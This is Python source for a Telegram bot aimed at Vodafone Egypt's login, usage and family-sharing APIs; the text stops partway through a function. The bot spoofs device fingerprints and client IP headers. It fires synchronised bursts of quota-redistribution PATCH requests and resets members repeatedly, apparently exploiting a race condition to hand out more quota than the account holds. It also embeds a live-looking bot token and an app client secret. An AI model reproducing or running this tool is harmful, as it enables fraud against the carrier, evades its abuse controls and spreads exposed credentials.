import asyncio
import base64
from collections import deque
from concurrent.futures import ThreadPoolExecutor, as_completed
import hashlib
import json
import os
import random
import re
import secrets
import socket
import string
import threading
import time
from urllib.parse import parse_qs, unquote, urlparse

import requests
from requests.adapters import HTTPAdapter
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    ConversationHandler,
    MessageHandler,
    filters,
)
import urllib3.util.connection as urllib3_cn


# ==================== إجبار IPv4 ====================
def _force_ipv4():
    urllib3_cn.allowed_gai_family = lambda: socket.AF_INET


_force_ipv4()

# ==================== الإعدادات ====================
BOT_TOKEN = "9227680723:AAHz25bBM5iC5yuzM2sSpwRSDG7zgCos08E"
admin_env = "8949099540"
try:
    ADMIN_IDS = [int(x.strip()) for x in admin_env.split(",") if x.strip()]
except ValueError:
    ADMIN_IDS = [8949099540]

if not BOT_TOKEN:
    raise ValueError("❌ خطأ: لم يتم العثور على BOT_TOKEN.")
if not ADMIN_IDS:
    raise ValueError("❌ خطأ: لم يتم العثور على ADMIN_ID.")

print(f"✅ تم تحميل الإعدادات. الآيدي: {ADMIN_IDS}")

WAIT_SINGLE_SUCCESS = 30
WAIT_AFTER_RESET_111 = 30
WAIT_HALF_MINUTE = 30
BURST_REQUESTS = 1
NEED_SUCCESS = 2
PRE_LAUNCH_WAIT = 5
REFRESH_EVERY_ROUNDS = 3
RESET_WAIT_AFTER_SUCCESS = 30
TOKEN_WORKERS = 4

RESET_QUOTA_111 = {"mi": "1", "voice": "1", "sms": "1"}

# ✅ الحد الأدنى اللي بنسيبه للأونر (10 لكل نوع)
SAFETY_MARGIN_MB = 10
SAFETY_MARGIN_MIN = 10
SAFETY_MARGIN_SMS = 10

# ==================== بصمات أجهزة مصرية ووكلاء ====================
EGYPT_DEVICE_PROFILES = [
    {"ua": "okhttp/4.12.0", "x-dev": "Xiaomi 25098RA98G", "ver": "2026.8.1.1", "build": "1198", "os": "16"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A165F", "ver": "2025.11.1", "build": "1063", "os": "16"},
    {"ua": "okhttp/4.10.0", "x-dev": "Xiaomi Redmi Note 13", "ver": "2026.7.2", "build": "1182", "os": "15"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A546E", "ver": "2026.6.4", "build": "1168", "os": "15"},
    {"ua": "okhttp/4.10.0", "x-dev": "Oppo CPH2557", "ver": "2026.5.1", "build": "1150", "os": "14"},
    {"ua": "okhttp/4.9.3", "x-dev": "Realme RMX3834", "ver": "2026.4.3", "build": "1141", "os": "14"},
    {"ua": "okhttp/4.12.0", "x-dev": "Samsung SM-A155F", "ver": "2026.3.8", "build": "1120", "os": "14"},
    {"ua": "okhttp/4.11.0", "x-dev": "Samsung SM-A245F", "ver": "2026.1.2", "build": "1092", "os": "13"},
    {"ua": "okhttp/4.12.0", "x-dev": "OnePlus Nord CE 3", "ver": "2026.4.1", "build": "1139", "os": "14"},
    {"ua": "okhttp/4.11.0", "x-dev": "Google Pixel 8", "ver": "2026.4.1", "build": "1142", "os": "14"},
]

WEB_USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 15; SM-A165F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Redmi Note 10S) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36",
]

# مخزن البروفايلات الناجحة مع الحفاظ على التنوع
SUCCESSFUL_PROFILES = []  # [{"channel": "mobile"|"web", "profile": dict}]
_PROFILES_LOCK = threading.Lock()


def record_successful_engine(channel: str, profile: dict):
    with _PROFILES_LOCK:
        build_val = profile.get("build")
        dev_val = profile.get("x-dev")
        for item in SUCCESSFUL_PROFILES:
            if (
                item["channel"] == channel
                and item["profile"].get("build") == build_val
                and item["profile"].get("x-dev") == dev_val
            ):
                return False
        SUCCESSFUL_PROFILES.append({"channel": channel, "profile": dict(profile)})
        if len(SUCCESSFUL_PROFILES) > 20:
            SUCCESSFUL_PROFILES.pop(0)
        return True


def _random_hex(length: int = 16) -> str:
    return "".join(random.choices("0123456789abcdef", k=length))


def _random_digital_id(length: int = 13) -> str:
    chars = string.ascii_uppercase + string.digits
    return "".join(random.choices(chars, k=length))


def generate_fake_ip() -> str:
    return (
        f"{random.randint(154, 197)}.{random.randint(1, 254)}."
        f"{random.randint(1, 254)}.{random.randint(1, 254)}"
    )


def normalize_msisdn(num) -> str:
    p = re.sub(r"\D", "", str(num or ""))
    if p.startswith("20") and len(p) == 12:
        return "0" + p[2:]
    if len(p) == 10 and p.startswith("1"):
        return "0" + p
    return p


def build_device_profile(idx: int, cycle_offset: int = 0) -> dict:
    # اختيار جهاز مختلف تماماً لكل خانة لمنع تكرار نفس البصمة في الجولة
    shuffled = list(EGYPT_DEVICE_PROFILES)
    rng = random.Random(f"{cycle_offset}-{idx}-{time.time_ns()}")
    rng.shuffle(shuffled)
    base = dict(shuffled[idx % len(shuffled)])
    # تنويع الـ build بشكل طفيف وواقعي
    if rng.random() < 0.5:
        base["build"] = str(rng.randint(1090, 1205))
    return {
        **base,
        "device_id": _random_hex(16),
        "digitalId": _random_digital_id(13),
        "web_ua": WEB_USER_AGENTS[(cycle_offset + idx) % len(WEB_USER_AGENTS)],
    }


def _shuffle_headers(raw: dict) -> dict:
    keys = list(raw.keys())
    random.shuffle(keys)
    return {k: raw[k] for k in keys}


# ==================== الصلاحيات ====================
ALLOWED_USERS = list(ADMIN_IDS)
ALLOWED_FILE = "allowed_users.json"

STAGGER_MIN = 0.8
STAGGER_MAX = 2.0

LOGIN_URL = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
MOBILE_CG_URL = "https://mobile.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
WEB_CG_URL = "https://web.vodafone.com.eg/services/dxl/cg/customerGroupAPI/customerGroup"
USAGE_URL = "https://mobile.vodafone.com.eg/services/dxl/usage/usageConsumptionReport"

WEB_AUTH_BASE = "https://web.vodafone.com.eg/auth/realms/vf-realm"
WEB_AUTHORIZE_URL = WEB_AUTH_BASE + "/protocol/openid-connect/auth"
WEB_TOKEN_URL = WEB_AUTH_BASE + "/protocol/openid-connect/token"
WEB_REDIRECT_URI = "https://web.vodafone.com.eg/spa/myHome"
WEB_CLIENT_ID = "website"

ASK_OWNER, ASK_PASSWORD, ASK_RESET_FIRST = range(3)
ASK_SQ_OWNER, ASK_SQ_PASS, ASK_SQ_MEMBER, ASK_SQ_QUOTA = range(10, 14)

USER_DATA = {}
ACTIVE_RUNS = {}


# ==================== أدوات ====================
def load_allowed():
    global ALLOWED_USERS
    try:
        with open(ALLOWED_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            ALLOWED_USERS = sorted(list(set(ALLOWED_USERS + [int(x) for x in data])))
    except FileNotFoundError:
        save_allowed()
    except Exception as e:
        print("load allowed err:", e)


def save_allowed():
    try:
        with open(ALLOWED_FILE, "w", encoding="utf-8") as f:
            json.dump(ALLOWED_USERS, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("save allowed err:", e)


def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS


def can_use(uid: int) -> bool:
    return is_admin(uid) or uid in ALLOWED_USERS


def build_tuned_session(pool_size=4):
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size, max_retries=0)
    s.mount("https://", adapter)
    s.mount("http://", adapter)
    return s


def sync_wait(target_mono, stop_event=None):
    while True:
        if stop_event and stop_event.is_set():
            return False
        remaining = target_mono - time.monotonic()
        if remaining <= 0:
            return True
        if remaining > 0.0025:
            time.sleep(min(remaining - 0.0015, 0.05))
        else:
            while time.monotonic() < target_mono:
                if stop_event and stop_event.is_set():
                    return False
            return True


def interruptible_sleep(seconds, stop_event, step=0.2):
    elapsed = 0.0
    while elapsed < seconds:
        if stop_event and stop_event.is_set():
            return False
        time.sleep(min(step, seconds - elapsed))
        elapsed += step
    return True


def safe_amount(val):
    if val is None:
        return None
    if isinstance(val, dict):
        a = val.get("amount")
        return a if a is not None else None
    return val


# ==================== LiveView ====================
class LiveView:
    def __init__(self, message, loop, max_lines=20):
        self.message = message
        self.loop = loop
        self.header = ""
        self.status = ""
        self.lines = deque(maxlen=max_lines)
        self.lock = threading.Lock()
        self._dirty = True
        self._final_state = None
        self._task = None
        self._last_text = None

    def set_header(self, text):
        with self.lock:
            self.header = text
            self._dirty = True

    def set_status(self, text):
        with self.lock:
            self.status = text
            self._dirty = True

    def log(self, text):
        with self.lock:
            self.lines.append(text)
            self._dirty = True

    def _render(self):
        with self.lock:
            parts = []
            if self.header:
                parts.append(self.header)
            if self.status:
                parts.append(self.status)
            if self.lines:
                parts.append("\n".join(self.lines))
            rendered = "\n\n".join(parts)
            return rendered[-3950:] if len(rendered) > 3950 else rendered

    def start(self):
        self._task = asyncio.run_coroutine_threadsafe(self._loop(), self.loop)

    def finalize(self, state):
        with self.lock:
            self._final_state = state
            self._dirty = True

    async def _loop(self):
        while True:
            await asyncio.sleep(1.0)
            with self.lock:
                dirty = self._dirty
                final_state = self._final_state
                self._dirty = False

            if not dirty and final_state is None:
                continue

            text = self._render()
            if text == self._last_text and final_state is None:
                continue
            self._last_text = text

            try:
                kb = None if final_state is not None else build_stop_keyboard()
                await self.message.edit_text(text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb)
            except Exception as e:
                if "Message is not modified" not in str(e):
                    print("edit err:", e)

            if final_state is not None:
                return


# ==================== LOGIN & TOKENS (موبايل + ويب حقيقي بالتبادل) ====================
def _gen_pkce_pair():
    verifier = base64.urlsafe_b64encode(secrets.token_bytes(32)).decode().rstrip("=")
    challenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).decode().rstrip("=")
    return verifier, challenge


def _extract_auth_params(html_text, url_str):
    session_code = execution = form_action = None
    if html_text:
        m_act = re.search(r'<form[^>]+id="kc-form-login"[^>]+action="([^"]+)"', html_text) or re.search(
            r'<form[^>]+action="([^"]*login-actions/authenticate[^"]*)"', html_text
        )
        if m_act:
            form_action = m_act.group(1).replace("&amp;", "&")
        m1 = re.search(r'name="session_code"\s+value="([^"]+)"', html_text) or re.search(
            r'value="([^"]+)"\s+name="session_code"', html_text
        )
        m2 = re.search(r'name="execution"\s+value="([^"]+)"', html_text) or re.search(
            r'value="([^"]+)"\s+name="execution"', html_text
        )
        if m1:
            session_code = unquote(m1.group(1))
        if m2:
            execution = unquote(m2.group(1))
    if url_str:
        qs = parse_qs(urlparse(url_str).query)
        session_code = session_code or qs.get("session_code", [None])[0]
        execution = execution or qs.get("execution", [None])[0]
    if form_action and (not session_code or not execution):
        fqs = parse_qs(urlparse(form_action).query)
        session_code = session_code or fqs.get("session_code", [None])[0]
        execution = execution or fqs.get("execution", [None])[0]
    return session_code, execution, form_action


def _extract_code_from_location(loc):
    if not loc:
        return None
    parsed = urlparse(loc)
    return parse_qs(parsed.query).get("code", [None])[0] or parse_qs(parsed.fragment).get("code", [None])[0]


def _login_web_pkce(msisdn, password, profile, sess):
    try:
        verifier, challenge = _gen_pkce_pair()
        state = secrets.token_hex(16)
        nonce = secrets.token_hex(16)
        fake_ip = generate_fake_ip()
        web_headers = _shuffle_headers({
            "User-Agent": profile.get("web_ua") or WEB_USER_AGENTS[0],
            "Accept-Language": "ar-EG,ar;q=0.9,en-US;q=0.8",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "x-agent-build": profile["build"],
            "X-Forwarded-For": fake_ip,
            "X-Real-IP": fake_ip,
        })
        r1 = sess.get(
            WEB_AUTHORIZE_URL,
            params={
                "client_id": WEB_CLIENT_ID,
                "redirect_uri": WEB_REDIRECT_URI,
                "state": state,
                "response_mode": "query",
                "response_type": "code",
                "scope": "openid",
                "nonce": nonce,
                "ui_locales": "ar",
                "code_challenge": challenge,
                "code_challenge_method": "S256",
            },
            headers=web_headers,
            allow_redirects=True,
            timeout=20,
        )
        session_code, execution, form_action = _extract_auth_params(r1.text, str(r1.url))
        if not session_code or not execution:
            return None

        if form_action:
            action = form_action if form_action.startswith("http") else f"https://web.vodafone.com.eg{form_action}"
        else:
            client_data = (
                base64.urlsafe_b64encode(
                    json.dumps({"ru": WEB_REDIRECT_URI, "rt": "code", "rm": "query", "st": state}).encode()
                )
                .decode()
                .rstrip("=")
            )
            action = (
                f"{WEB_AUTH_BASE}/login-actions/authenticate"
                f"?session_code={session_code}&execution={execution}"
                f"&client_id={WEB_CLIENT_ID}&tab_id={session_code[:8]}"
                f"&client_data={client_data}"
            )

        r2 = sess.post(
            action,
            data={"username": msisdn, "password": password, "rememberMe": "on"},
            headers=web_headers,
            allow_redirects=False,
            timeout=20,
        )
        if r2.status_code not in (302, 303):
            return None
        loc = r2.headers.get("Location", "")
        code = _extract_code_from_location(loc)
        if not code and loc:
            r3 = sess.get(loc, headers=web_headers, allow_redirects=True, timeout=20)
            code = _extract_code_from_location(str(r3.url)) or _extract_code_from_location(
                r3.headers.get("Location", "")
            )
        if not code:
            return None

        r4 = sess.post(
            WEB_TOKEN_URL,
            data={
                "code": code,
                "grant_type": "authorization_code",
                "client_id": WEB_CLIENT_ID,
                "redirect_uri": WEB_REDIRECT_URI,
                "code_verifier": verifier,
            },
            headers=_shuffle_headers({
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": profile.get("web_ua") or WEB_USER_AGENTS[0],
                "Origin": "https://web.vodafone.com.eg",
                "Referer": "https://web.vodafone.com.eg/",
            }),
            timeout=20,
        )
        if r4.status_code == 200:
            return r4.json().get("access_token")
    except Exception:
        return None
    return None


def _login_mobile_grant(msisdn_norm, password, profile, sess):
    fake_ip = generate_fake_ip()
    headers = _shuffle_headers({
        "User-Agent": profile["ua"],
        "Accept": "application/json, text/plain, */*",
        "Accept-Encoding": "gzip",
        "silentLogin": "true",
        "clientId": "AnaVodafoneAndroid",
        "Accept-Language": "ar-EG",
        "x-agent-region": "EG",
        "x-agent-country": "EG",
        "x-agent-operatingsystem": profile["os"],
        "x-agent-device": profile["x-dev"],
        "x-agent-version": profile["ver"],
        "x-agent-build": profile["build"],
        "device-id": profile["device_id"],
        "digitalId": profile["digitalId"],
        "msisdn": msisdn_norm,
        "X-Forwarded-For": fake_ip,
        "X-Real-IP": fake_ip,
        "CF-Connecting-IP": fake_ip,
    })
    for scope_val in ("openid", ""):
        payload = {
            "grant_type": "password",
            "username": msisdn_norm,
            "password": password,
            "client_secret": "dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN",
            "client_id": "AnaVF",
        }
        if scope_val:
            payload["scope"] = scope_val
        try:
            r = sess.post(LOGIN_URL, data=payload, headers=headers, timeout=25)
            if r.status_code == 200:
                token = r.json().get("access_token")
                if token:
                    return token
            if r.status_code == 400 and "invalid_scope" in r.text and scope_val == "openid":
                continue
            break
        except Exception:
            break
    return None


def login_with_profile(msisdn, password, profile, preferred_channel="mobile"):
    msisdn_norm = normalize_msisdn(msisdn)
    sess = build_tuned_session(2)
    try:
        if preferred_channel == "web":
            # محاولة الويب الحقيقي أولاً للتوكنات المخصصة للويب، ثم fallback للموبايل
            tok = _login_web_pkce(msisdn_norm, password, profile, sess)
            if tok:
                return tok, "web"
            tok = _login_mobile_grant(msisdn_norm, password, profile, sess)
            if tok:
                return tok, "mobile"
        else:
            tok = _login_mobile_grant(msisdn_norm, password, profile, sess)
            if tok:
                return tok, "mobile"
            tok = _login_web_pkce(msisdn_norm, password, profile, sess)
            if tok:
                return tok, "web"
        raise ValueError("Failed to obtain access_token")
    finally:
        sess.close()


def _fetch_one_slot(owner, password, slot_idx, cycle_offset, log, stop_event):
    if stop_event and stop_event.is_set():
        return None
    if slot_idx > 0:
        stagger = random.uniform(STAGGER_MIN, STAGGER_MAX)
        if not interruptible_sleep(stagger, stop_event, step=0.1):
            return None

    # الخانات الزوجية موبايل، والخانات الفردية ويب لضمان 50% موبايل و 50% ويب
    wanted_channel = "mobile" if (slot_idx % 2 == 0) else "web"

    for try_no in range(3):
        if stop_event and stop_event.is_set():
            return None
        profile = build_device_profile(slot_idx + (try_no * 5), cycle_offset=cycle_offset)
        try:
            tok, actual_ch = login_with_profile(owner, password, profile, preferred_channel=wanted_channel)
            if tok:
                label = f"📱 {profile['x-dev']}" if actual_ch == "mobile" else "🌐 ويب (PKCE)"
                log(f"✅ توكن #{slot_idx + 1} جاهز ({label})")
                return {"token": tok, "profile": profile, "channel": actual_ch}
        except Exception:
            pass
        if try_no < 2 and not interruptible_sleep(1.0, stop_event, step=0.1):
            return None

    log(f"❌ فشل توكن #{slot_idx + 1}")
    return None


def get_tokens(owner, password, target_count, log=print, stop_event=None, cycle_offset=0):
    if target_count <= 0:
        return []
    if target_count == 1 or (stop_event and stop_event.is_set()):
        item = _fetch_one_slot(owner, password, 0, cycle_offset, log, stop_event)
        return [item] if item else []

    log(f"⚡ سحب {target_count} توكنات بالتوازي (📱 موبايل + 🌐 ويب)...")
    slots = [None] * target_count
    workers_n = min(TOKEN_WORKERS, target_count)

    with ThreadPoolExecutor(max_workers=workers_n) as ex:
        fut_map = {
            ex.submit(_fetch_one_slot, owner, password, idx, cycle_offset, log, stop_event): idx
            for idx in range(target_count)
        }
        for fut in as_completed(fut_map):
            if stop_event and stop_event.is_set():
                break
            idx = fut_map[fut]
            try:
                slots[idx] = fut.result()
            except Exception:
                slots[idx] = None

    return [t for t in slots if t is not None]


# ==================== GET USAGE (OWNER QUOTA) ====================
def get_owner_quota(owner, token_info):
    """دالة بتجيب استهلاك الأونر المتاح، وبتخصم 10 من كل نوع كهامش أمان"""
    owner_norm = normalize_msisdn(owner)
    headers = build_headers("mobile", token_info, owner_norm)[0]
    params = {
        "@type": "aggregated",
        "bucket.product.publicIdentifier": owner_norm,
    }
    try:
        sess = build_tuned_session(2)
        r = sess.get(USAGE_URL, headers=headers, params=params, timeout=25)
        sess.close()

        if r.status_code != 200:
            return None

        data = r.json()

        basic_data_mb = 0
        basic_voice_min = 0
        basic_sms_count = 0

        for item in data if isinstance(data, list) else []:
            if not isinstance(item, dict):
                continue
            if item.get("@type") == "OTHERS":
                for bucket in item.get("bucket", []):
                    u_type = bucket.get("usageType")
                    if u_type == "nc - data":
                        for balance in bucket.get("bucketBalance", []):
                            if balance.get("@type") == "Remaining":
                                val = safe_amount(balance.get("remainingValue"))
                                if val is not None:
                                    basic_data_mb = val
                    if u_type == "nc - voice":
                        for balance in bucket.get("bucketBalance", []):
                            if balance.get("@type") == "Remaining":
                                val = safe_amount(balance.get("remainingValue"))
                                if val is not None:
                                    basic_voice_min = val
                    if u_type == "nc - sms":
                        for balance in bucket.get("bucketBalance", []):
                            if balance.get("@type") == "Remaining":
                                val = safe_amount(balance.get("remainingValue"))
                                if val is not None:
                                    basic_sms_count = val

        final_mi = max(0, int(basic_data_mb) - SAFETY_MARGIN_MB)
        final_voice = max(0, int(basic_voice_min) - SAFETY_MARGIN_MIN)
        final_sms = max(0, int(basic_sms_count) - SAFETY_MARGIN_SMS)

        return {"mi": final_mi, "voice": final_voice, "sms": final_sms}

    except Exception as e:
        print(f"Error getting owner usage: {e}")
        return None


# ==================== GET FAMILY MEMBERS ====================
def get_family_members(owner, token_info):
    owner_norm = normalize_msisdn(owner)
    headers = build_headers("mobile", token_info, owner_norm)[0]
    params = {"type": "Family"}
    try:
        sess = build_tuned_session(2)
        r = sess.get(MOBILE_CG_URL, headers=headers, params=params, timeout=25)
        sess.close()

        if r.status_code == 404:
            return []

        if r.status_code != 200:
            print(f"Failed to get members. Status: {r.status_code}")
            return []

        data = r.json()
        items = data if isinstance(data, list) else [data]

        active_phones = set()

        for item in items:
            members = item.get("parts", {}).get("member", [])
            for m in members:
                if m.get("type") == "Member":
                    if str(m.get("status", "0")) != "0":
                        ids = m.get("id", [])
                        if ids and len(ids) > 0:
                            phone = normalize_msisdn(ids[0].get("value", ""))
                            if phone:
                                active_phones.add(phone)

        return list(active_phones)

    except Exception as e:
        print(f"Error getting members: {e}")
        return []


# ==================== PAYLOADS & HEADERS ====================
def build_redistribute_payload(owner, member, mi, voice, sms, source_type="mobile"):
    created_by = "WebsiteConsumer" if source_type == "web" else "MobileApp"
    return {
        "category": [{"listHierarchyId": "TemplateID", "value": "880"}],
        "createdBy": {"value": created_by},
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "MI", "value": str(mi)},
                    {"characteristicName": "Voice", "value": str(voice)},
                    {"characteristicName": "SMS", "value": str(sms)},
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": normalize_msisdn(owner)}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": normalize_msisdn(member)}], "type": "Member"},
            ],
        },
        "type": "QuotaRedistribution",
    }


def build_headers(source_type, token_info, owner):
    token = token_info["token"]
    profile = token_info["profile"]
    owner_norm = normalize_msisdn(owner)
    fake_ip = generate_fake_ip()

    if source_type == "mobile":
        raw_h = {
            "User-Agent": profile["ua"],
            "Connection": "Keep-Alive",
            "Accept": "application/json",
            "Accept-Encoding": "gzip",
            "api-version": "v2",
            "device-id": profile["device_id"],
            "digitalId": profile["digitalId"],
            "x-agent-operatingsystem": profile["os"],
            "clientId": "AnaVodafoneAndroid",
            "x-agent-device": profile["x-dev"],
            "x-agent-version": profile["ver"],
            "x-agent-build": profile["build"],
            "Accept-Language": "ar-EG",
            "x-agent-region": "EG",
            "x-agent-country": "EG",
            "Content-Type": "application/json; charset=UTF-8",
            "Authorization": f"Bearer {token}",
            "msisdn": owner_norm,
            "X-Forwarded-For": fake_ip,
            "X-Real-IP": fake_ip,
            "CF-Connecting-IP": fake_ip,
        }
        return _shuffle_headers(raw_h), MOBILE_CG_URL, None, f"📱 {profile['x-dev']}"
    else:
        raw_h = {
            "Accept": "application/json",
            "Accept-Language": "ar-EG,ar;q=0.9",
            "Content-Type": "application/json",
            "Origin": "https://web.vodafone.com.eg",
            "Referer": "https://web.vodafone.com.eg/spa/familySharing",
            "User-Agent": profile.get("web_ua") or WEB_USER_AGENTS[0],
            "clientId": "WebsiteConsumer",
            "api-version": "v2",
            "x-agent-build": profile["build"],
            "Authorization": f"Bearer {token}",
            "msisdn": owner_norm,
            "X-Forwarded-For": fake_ip,
            "X-Real-IP": fake_ip,
            "CF-Connecting-IP": fake_ip,
        }
        cookies = {
            "GUEST_LANGUAGE_ID": "ar_EG",
            "firstLogin": "true",
            "msisdn": owner_norm,
            "countryCode": "EG",
            "sid": _random_hex(16),
        }
        return _shuffle_headers(raw_h), WEB_CG_URL, cookies, "🌐 ويب (مصر)"


# ==================== INSTANT RESET FOR MEMBERS ====================
def reset_members_burst(owner, members, quota_vals, tokens, stop_event, log, label="تنزيل"):
    if not members:
        return True

    owner_norm = normalize_msisdn(owner)
    log(f"⚡ تجهيز {label} لـ {len(members)} عضو إلى ({quota_vals['mi']}م | {quota_vals['voice']}د | {quota_vals['sms']}ر)...")
    prepared_items = []

    for idx, member in enumerate(members):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[5].close()
            return False

        member_norm = normalize_msisdn(member)
        tok_info = tokens[idx % len(tokens)]
        # استخدام قناة التوكن الفعلية (أو التناوب بين موبايل وويب)
        src = tok_info.get("channel") if len(tokens) > 1 else ("mobile" if idx % 2 == 0 else "web")
        headers, url, cookies, platform = build_headers(src, tok_info, owner_norm)
        payload_json = json.dumps(
            build_redistribute_payload(
                owner_norm, member_norm, quota_vals["mi"], quota_vals["voice"], quota_vals["sms"], source_type=src
            ),
            separators=(",", ":"),
        )

        sess = build_tuned_session(2)
        req = requests.Request("PATCH", url, data=payload_json, headers=headers, cookies=cookies)
        prepared = sess.prepare_request(req)
        prepared_items.append((idx, member_norm, src, tok_info["profile"], platform, sess, prepared))

    n_shots = len(prepared_items)
    barrier = threading.Barrier(n_shots)
    launch_mono = time.monotonic() + 0.05
    results = []
    results_lock = threading.Lock()

    def worker(idx, member_norm, src, prof, platform, sess, prepared):
        try:
            barrier.wait(timeout=5)
        except threading.BrokenBarrierError:
            pass

        if not sync_wait(launch_mono, stop_event) or (stop_event and stop_event.is_set()):
            sess.close()
            return

        try:
            r = sess.send(prepared, timeout=25)
            is_ok = r.status_code in (200, 201)
            if is_ok:
                record_successful_engine(src, prof)
            res = {
                "idx": idx,
                "member": member_norm,
                "platform": platform,
                "ok": is_ok,
                "code": r.status_code,
            }
        except Exception:
            res = {
                "idx": idx,
                "member": member_norm,
                "platform": platform,
                "ok": False,
                "code": None,
            }
        finally:
            sess.close()

        with results_lock:
            results.append(res)

    log("🚀 إطلاق التنزيل الفوري الآن!")
    threads = [threading.Thread(target=worker, args=item, daemon=True) for item in prepared_items]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=30)

    results.sort(key=lambda x: x["idx"])
    for r in results:
        mark = "✅" if r["ok"] else "❌"
        code_txt = f" ({r['code']})" if r.get("code") else ""
        log(f"📉 {mark} {r['member']} [{r['platform']}]{code_txt}")

    ok_count = sum(1 for r in results if r["ok"])
    log(f"⚡ انتهى {label}: نجح {ok_count}/{n_shots}.")
    return (not (stop_event and stop_event.is_set())) and (ok_count > 0)


# ==================== THE MULTI-SHOT BURST ROUND ====================
def launch_multi_requests(owner, members, quota_data, tokens, requests_per_member, stop_event, log):
    owner_norm = normalize_msisdn(owner)
    total_requests = len(members) * requests_per_member
    if len(tokens) < total_requests:
        log(f"⚠️ مفيش توكنات كافية (مطلوب {total_requests}، متاح {len(tokens)})!")
        return 0, []

    log(f"🛠️ جاري تجهيز {total_requests} طلب (📱 موبايل + 🌐 ويب) من أصل {len(tokens)} توكنات...")
    prepared_items = []

    req_idx = 0
    for member in members:
        member_norm = normalize_msisdn(member)
        for _ in range(requests_per_member):
            if stop_event and stop_event.is_set():
                for item in prepared_items:
                    item[5].close()
                return 0, []

            tok_info = tokens[req_idx % len(tokens)]
            # التوزيع المتوازن: زوجي = موبايل، فردي = ويب (مع مطابقة توكن كل قناة)
            src = "mobile" if req_idx % 2 == 0 else "web"

            headers, url, cookies, platform = build_headers(src, tok_info, owner_norm)
            payload_json = json.dumps(
                build_redistribute_payload(
                    owner_norm, member_norm, quota_data["mi"], quota_data["voice"], quota_data["sms"], source_type=src
                ),
                separators=(",", ":"),
            )

            session = build_tuned_session(2)
            req = requests.Request("PATCH", url, data=payload_json, headers=headers, cookies=cookies)
            prepared = session.prepare_request(req)
            prepared_items.append((req_idx, src, tok_info["profile"], member_norm, platform, session, prepared))
            req_idx += 1

    log(f"⏳ انتظار {PRE_LAUNCH_WAIT} ثواني قبل إطلاق النار...")
    for sec in range(PRE_LAUNCH_WAIT, 0, -1):
        if stop_event and stop_event.is_set():
            for item in prepared_items:
                item[5].close()
            return 0, []
        log(f"⏱️ {sec}...")
        if not interruptible_sleep(1.0, stop_event, step=0.1):
            for item in prepared_items:
                item[5].close()
            return 0, []

    log(f"🚀 إطلاق الـ {total_requests} طلبات الآن في نفس اللحظة!")

    barrier = threading.Barrier(total_requests)
    launch_mono = time.monotonic() + 0.1
    results, results_lock = [], threading.Lock()

    def worker(i, src, prof, member_norm, platform, session, prepared):
        try:
            barrier.wait(timeout=5)
        except threading.BrokenBarrierError:
            pass
        if not sync_wait(launch_mono, stop_event) or (stop_event and stop_event.is_set()):
            session.close()
            return
        try:
            r = session.send(prepared, timeout=25)
            is_ok = r.status_code in (200, 201)
            if is_ok:
                record_successful_engine(src, prof)
            res = {
                "idx": i,
                "ok": is_ok,
                "code": r.status_code,
                "member": member_norm,
                "platform": platform,
            }
        except Exception:
            res = {"idx": i, "ok": False, "code": None, "member": member_norm, "platform": platform}
        finally:
            session.close()
        with results_lock:
            results.append(res)

    threads = [threading.Thread(target=worker, args=p, daemon=True) for p in prepared_items]
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=32)

    results.sort(key=lambda x: x["idx"])
    successes = [r for r in results if r["ok"]]
    for r in results:
        mark = "✅" if r["ok"] else "❌"
        code_txt = f" ({r['code']})" if r.get("code") else ""
        log(f"{mark} {r['platform']} -> {r['member']}{code_txt}")

    log(f"📊 نتيجة الضربة: نجح {len(successes)} من {total_requests} طلبات.")
    return len(successes), successes


# ==================== SMART RESET SEQUENCE ====================
def reset_single_member_111(owner, member, tokens, stop_event, log):
    attempt = 0
    while not stop_event.is_set():
        attempt += 1
        log(f"🔄 محاولة إرجاع ({member}) إلى (1, 1, 1) رقم {attempt}...")
        reset_ok = reset_members_burst(
            owner, [member], RESET_QUOTA_111, tokens, stop_event, log, label=f"إرجاع {member}"
        )
        if stop_event.is_set():
            return False

        if reset_ok:
            log(f"✅ تم بنجاح نزول ({member}) إلى (1, 1, 1) — تم تخطيه للعملية التالية.")
            return True
        else:
            log(f"⚠️ لم ينجح نزول ({member}) — انتظار {RESET_WAIT_AFTER_SUCCESS} ثانية وإعادة المحاولة...")
            if not interruptible_sleep(RESET_WAIT_AFTER_SUCCESS, stop_event):
                return False

    return False


def smart_reset_sequence(owner, success_members, tokens, stop_event, log):
    log(f"🧹 بدء حلقة الإرجاع للأرقام الناجحة فقط ({len(success_members)} أرقام)...")

    for member in success_members:
